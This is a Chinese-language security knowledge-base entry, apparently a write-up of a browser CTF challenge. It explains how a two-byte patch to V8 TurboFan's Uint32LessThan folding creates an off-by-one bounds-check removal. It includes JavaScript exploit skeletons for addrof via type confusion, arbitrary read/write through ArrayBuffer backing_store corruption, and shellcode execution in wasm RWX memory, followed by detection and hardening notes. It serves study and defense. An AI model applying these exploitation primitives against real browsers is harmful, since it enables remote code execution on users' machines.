---
id: binary-pwn-browser-v8-turbofan-uint32lessthan-plus1-checkbounds-off-by-one
title: V8 TurboFan Uint32LessThan 常量折叠被改为 left < right+1（两字节 patch）：CheckBounds 判 index==length 越界为真被删成 off-by-one；idx&0xfff/数组取值/Phi 让范围非单值绕过 LoadElimination 消除，double 数组 OOB → 类型混淆 addrof → ArrayBuffer backing_store 任意读写 → wasm rwx shellcode
type: scenario
domain: binary
path: binary/pwn/browser
technique: v8-turbofan-uint32lessthan-plus1-checkbounds-off-by-one
tags:
- v8
- turbofan
- browser-pwn
- checkbounds
- off-by-one
- type-confusion
- addrof
- arraybuffer
- wasm
- shellcode
- jit
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1285
  verified_at: '2026-12-15T04:47:56+08:00'
  notes: 已对照原文与 8 张截图核对：CheckBounds 优化流程、Uint32LessThan 折叠 left<right+1 的两字符 patch、三种非单值绕过(idx&0xfff/数组 load/Phi)与 IR 截图一致；EXP 的 double_map+0xa0、victim_jsarray.a5 对应 backing_store、wasm 指针链偏移 0x17/0x7/0xf/0x3f 与原文一致，图 08 弹计算器佐证；未复现
url: /docs/binary/pwn/browser/binary-pwn-browser-v8-turbofan-uint32lessthan-plus1-checkbounds-off-by-one/
draft: false
kb_aliases:
- growupjs V8 off-by-one
- Uint32LessThan +1 patch
- CheckBounds off-by-one V8
- MachineOperatorReducer 常量折叠 +1
- V8 type confusion addrof ArrayBuffer
- wasm rwx shellcode V8
---

## 一句话结论

V8 被改了两字节：`MachineOperatorReducer::Reduce` 对 `kUint32LessThan` 的常量折叠从 `ReplaceBool(m.left().Value() < m.right().Value())` 改成 `ReplaceBool(m.left().Value() < m.right().Value() + 1)`。于是 `CheckBounds` 在 `index == length` 时也被判为界内，边界检查被折叠删除，`arr[index]` 产生 1 个元素的 off-by-one 越界；再经 `arr[index]` 读相邻对象 map 构造类型混淆 → addrof → 改 ArrayBuffer backing_store 任意地址读写 → 往 wasm rwx 区域写 shellcode 执行。

## 原理

- **CheckBounds 优化流程**：simplified-lowering 阶段 `VisitCheckBounds` 不再直接删除 CheckBound，而是按 `kAbortOnOutOfBounds`/`kDeoptOnOutOfBounds` 模式替换为 `CheckedUint32Bounds`；EffectControlLinearizer 的 `LowerCheckedUint32Bounds` 把它降成 `Uint32LessThan(index, limit)` + Branch（abort 分支 Unreachable）；late optimize 阶段 `MachineOperatorReducer::Reduce` 对 `kUint32LessThan` 做常量折叠（`m.IsFoldable(){ return ReplaceBool(m.left().Value() < m.right().Value()); }`）。当静态类型推断出 index 恒等于 range 且 `left.Min() >= right.Max()` 时，折叠为 false → 越界分支不可达被 branch elimination 剪掉。
- **两字节 patch**：`return ReplaceBool(m.left().Value() < m.right().Value() + 1);`。当 `index == length`（如 length 4 访问 `arr[4]`）时 `4 < 4 + 1` 为 true → `Uint32LessThan` 恒真折叠 → 边界检查被去掉 → off-by-one。
- **简单样例为何不触发**：样例 `index=4` 是常量：`LoadElimination` 把数组 length 的 `LoadField[+24]` 换成 `NumberConstant[4]`；`Typer` 对 `CheckBounds`（`OperationTyper::CheckBounds` 取 index 与 `Range(0, length.Max()-1)` 交集）得出 `Range(4,4)`；`TypeNarrowingReducer` 见 `left_type.Min() >= right_type.Max()`（4≥4）把 `NumberLessThan(43,16)` 置为 singleton_false，`ConstantFoldingReducer` 用 `HeapConstant false` 替换，`Branch` 变 `Dead`，`LoadElement` 被 `DeadCodeElimination` 删除，返回 undefined（图 02/03/07，`--trace-turbo`/`--trace-turbo-reduction` 可见）。
- **绕过（让 index 的静态范围非单值，不满足折叠为永假条件 `left.Min() >= right.Max()`）**：
  1. `idx &= 0xfff`：`SpeculativeNumberBitwiseAnd` 被 `OperationTyper::NumberBitwiseAnd` 推断为 Range(0,4)（lhs 255、rhs 4），CheckBounds 得 Range(0,4)，不满足永假 → 落入 patched 折叠（图 05）；
  2. 从另一个数组 load index：typer 只能推出 Signed32 / Range(0, 2147483646)（图 06）；
  3. 用 `Phi` 节点：分支里 index 取 0/4，Phi 类型为并集 Range(0,4)（图 07）。
- **利用链**：off-by-one 读到紧邻对象的 map：
  - 泄露 `double_map`（`PACKED_DOUBLE_ELEMENTS` 的 map）与 `element_map = double_map + 0xa0`（`PACKED_ELEMENTS` map）。不能直接向 PACKED_ELEMENTS map 位置写 double（会被转成 HeapNumber），所以先 `arr=[double_map×4]; arr[4]=element_map` 造出类型混淆对象 `double_map_obj`；
  - `addrof(obj)`：`a=[obj×4]; a[4]=double_map_obj; return a[0]` → 对象数组被按 double 读回，得到对象地址；
  - 任意读写：用带 30 个 properties 的数组 map（`array_map`）经 `b[2]=array_map` 把 JSArray 的 map 改掉，并在其紧邻高地址放 `new ArrayBuffer(0x100)`；此时 `victim_jsarray.a5` 落在 ArrayBuffer 的 `backing_store` 字段上，改 backing_store 即任意地址读写；
  - 写 shellcode：`addrof(wasm exported function)` → DataView 读 `SharedFunctionInfo`(+0x17) → `WasmExportedFunctionData`(+0x7) → `WasmInstanceObject`(+0xf) → `imported_function_targets`(+0x3f) → `rwx_area`(+0)，把 shellcode 写入 rwx 区后调 wasm 函数（图 08 弹计算器）。
- **为什么成立**：`+1` 只破坏了"边界比较的常量折叠"这一环；一旦 index 静态范围不是单值（不被 TypeNarrowing/ConstantFolding 判永假），patched 折叠在 index==length 时给出 true，让 JIT 生成缺失边界检查的越界访问。

## 触发条件

- V8 存在该 patch（`MachineOperatorReducer::Reduce` kUint32LessThan 折叠 `... < ... + 1`）。
- index 的静态范围非单值（位与 mask / 从数组 load / Phi），可绕过 LoadElimination+TypeNarrowing 的永假折叠路径。
- 可触发 JIT（重复调用 0x10000 次以上热点）。
- 有 d8 或对应浏览器环境；利用偏移依赖 V8 版本（本例 d8 调试版）。

## 利用步骤

1. 看 `VisitCheckBounds`/`LowerCheckedUint32Bounds`/`MachineOperatorReducer::Reduce` 确认 patch `left < right + 1`。
2. 用 `--trace-turbo` / `--trace-turbo-reduction` 观察样例 IR：`LoadElimination` 把 length 换成常量 4、Typer 把 CheckBounds 缩成 Range(4,4)、NumberLessThan 折叠 false → 死代码删除。
3. 构造 `arr[index]` 且 index 经 `idx &= 0xfff`、数组 load 或 if 分支 Phi 使 range=(0,4)，循环 10000 次热身 JIT。
4. 用 off-by-one 泄露 map：`get_map_opt` 返回 `[arr[index], arr, arr_ele]`；`double_map=tmp[0]`；`element_map=double_map+0xa0`。
5. 造 addrof：`prepare_double_map_opt`（`[double_map×4]`, `arr[4]=element_map`）得 `double_map_obj`；`addrof(obj)` 通过 `[obj×4]` 的 off-by-one 写入 `double_map_obj` 后读 `a[0]` 得对象地址。
6. 任意读写：`get_array_map_opt` 取带 30 个 in-object properties 的 `array_map`；`get_victim_obj_opt` 写 `b[2]=array_map` 后紧跟 `new ArrayBuffer(0x100)`；通过 `victim_jsarray.a5` 读写 backing_store。
7. 沿 wasm 指针链：`dv.getFloat64(0x17)` SharedFunctionInfo → `0x7` WasmExportedFunctionData → `0xf` WasmInstanceObject → `0x3f` imported_function_targets → `0` rwx_area；写 shellcode 后调 wasm 函数。

## PoC

无完整可执行 PoC（原文 EXP 很长，核心骨架如下）：

```js
// 1) 绕过 LoadElimination：让 index 静态范围非单值（&0xfff / 数组 load / Phi）
function opt_me(idxIn) {
  let arr = [1.1, 2.2, 3.3, 4.4];
  let idx = idxIn & 0xfff;      // NumberBitwiseAnd -> Range(0,4)
  if (idxIn == 4) idx = 4;      // 或 if 分支 -> Phi Range(0,4)
  return arr[idx];              // index==length(4) 时 patched 折叠判 true -> off-by-one
}
for (let i = 0; i < 0x10000; ++i) opt_me(i);
```

```js
// 2) 类型混淆 / addrof 思路（原文）
double_map  = tmp[0];                                            // 读到的 PACKED_DOUBLE_ELEMENTS map
element_map = Add(Int64.fromDouble(double_map), 0xa0).asDouble(); // PACKED_ELEMENTS map
// prepare_double_map_opt: arr=[double_map x4]; arr[4]=element_map;
// addrof_opt: a=[obj x4]; a[4]=double_map_obj; return a[0] -> 对象地址
```

```js
// 3) 任意读写 + wasm rwx（原文地址链）
victim_jsarray.a5 = f_obj_addr.asDouble();
let dv = new DataView(victim_arraybuffer);
SharedFunctionInfo_addr       = dv.getFloat64(0x17, true);
WasmExportedFunctionData_addr = dv.getFloat64(0x7, true);
WasmInstanceObject_addr       = dv.getFloat64(0xf, true);
imported_function_targets_addr = dv.getFloat64(0x3f, true);
rwx_area = dv.getFloat64(0, true);
victim_jsarray.a5 = rwx_area.asDouble();
new Uint8Array(victim_arraybuffer).set(shellcode_calc);   // 写 shellcode
f();                                                       // 调 wasm 函数 -> 执行 shellcode
```

说明：原文用 d8 验证（`--allow-natives-syntax`），EXP 依赖具体 V8 版本偏移（0xa0、0x17/0x7/0xf/0x3f 等）；PoC 未在本机执行，仅用于授权测试。

## 变体与关联

- 关联：[[binary-pwn-browser-v8-reduceint32add-2plus2eq5-typer-hardening-oob]]（同为 MachineOperatorReducer 常量折叠被注入错误常量）、[[binary-pwn-browser-v8-math-expm1-minuszero-type-checkbounds-oob]]、[[binary-pwn-browser-v8-escape-analysis-mergefields-phi-type-checkbounds-oob]]（同为 CheckBounds 被错误类型/范围判冗余删除而 OOB）、[[binary-pwn-browser-v8-oob-double-array-arraybuffer-backingstore-jit-rwx-shellcode]]（同类 OOB→ArrayBuffer→wasm rwx 利用链）。
- 变体：让 range 非单值还可 `arr2[i]`（Signed32）、Phi 并集、或消除 LoadElimination 对 length 的常量传播；`+1` 可换成其他偏移做 off-by-N。
- 边界：未 patch 的 V8 无此 OOB；CheckBounds 被改为直接 abort 或 index 始终折叠为永假时不可用；偏移依赖版本。

## 检测与防御

- 防御：V8 的常量折叠必须与 CheckBounds 的 range 推导一致（`ReplaceBool(K < K)` 类折叠不能与 `+1` 之类不一致）；CheckBounds 不应因类型推断被轻易删去/折叠为永真；保持 TurboFan typer 正确性并审计常量折叠补丁。
- 检测：异常 JS 长循环触发热点、ArrayBuffer backing_store 被改、wasm 代码页被写入非引擎生成字节、进程弹出计算器等异常行为。
- 加固：现代 V8 的 sandbox/代码指针表/指针压缩降低任意读写收益；wasm 代码页 W^X（不可写）；对 JIT 产物做校验与 CFI。
